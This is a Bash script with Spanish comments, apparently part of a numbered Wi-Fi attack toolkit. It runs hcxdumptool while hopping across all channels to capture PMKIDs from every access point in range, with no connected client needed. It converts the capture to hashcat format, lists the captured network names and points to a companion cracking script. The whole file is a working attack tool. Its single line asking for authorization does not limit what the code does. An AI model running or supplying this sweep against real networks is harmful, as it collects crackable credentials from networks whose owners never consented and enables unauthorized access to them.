#!/usr/bin/env bash
# =============================================================================
#  10-pmkid-multi.sh — Captura PMKID de TODAS las redes al alcance (multicanal)
# =============================================================================
#  A diferencia del 01 (una red), aquí hcxdumptool SALTA entre canales y recoge
#  los PMKID de cuantos APs los suelten (ataque "clientless": no hace falta que
#  haya nadie conectado). Ideal para un barrido rápido de un entorno.
#
#  !!  Captura de TODO el entorno: úsalo solo donde tengas autorización.  !!
#  Uso:   sudo bash 10-pmkid-multi.sh [segundos]     (por defecto 90)
# =============================================================================
DIR="$(cd "$(dirname "$0")" && pwd)"; source "$DIR/lib.sh"; need_root "$@"
T="${1:-90}"
cd "$CAP_DIR"
N="pmkid-multi-$(date +%Y%m%d-%H%M%S)"

limpiar(){ pkill -f "hcxdumptool -i $IF_ATACA" 2>/dev/null; monitor_off "$IF_ATACA"; }
trap limpiar EXIT INT TERM

info "Barrido PMKID multicanal durante ${T}s (Ctrl+C para parar antes)…"
monitor_on "$IF_ATACA"
# Sin -c fijo: hcxdumptool salta de canal solo y recoge PMKID de todos los APs.
timeout "$T" hcxdumptool -i "$IF_ATACA" -w "$N.pcapng" 2>/dev/null
sleep 1

if [ -s "$N.pcapng" ]; then
  info "Convirtiendo a hashcat…"
  hcxpcapngtool -o "$N.hc22000" "$N.pcapng" >/dev/null 2>&1
  chown "$SUDO_USER:" "$N".* 2>/dev/null
  if [ -s "$N.hc22000" ]; then
    redes=$(grep -c . "$N.hc22000")
    ok "Capturados $redes hashes (PMKID/handshake) en: $CAP_DIR/$N.hc22000"
    echo "   Redes:"; cut -d'*' -f6 "$N.hc22000" | while read -r h; do
      python3 -c "import sys;print('   - '+bytes.fromhex(sys.argv[1]).decode('utf-8','ignore'))" "$h" 2>/dev/null; done | sort -u
    ok "Crackéalos en el PC:  bash $DIR/crackear-en-pc.sh $CAP_DIR/$N.hc22000"
  else
    warn "No se obtuvo ningún PMKID (los APs cercanos pueden no soltarlo)."
  fi
else
  warn "No se capturó nada."
fi
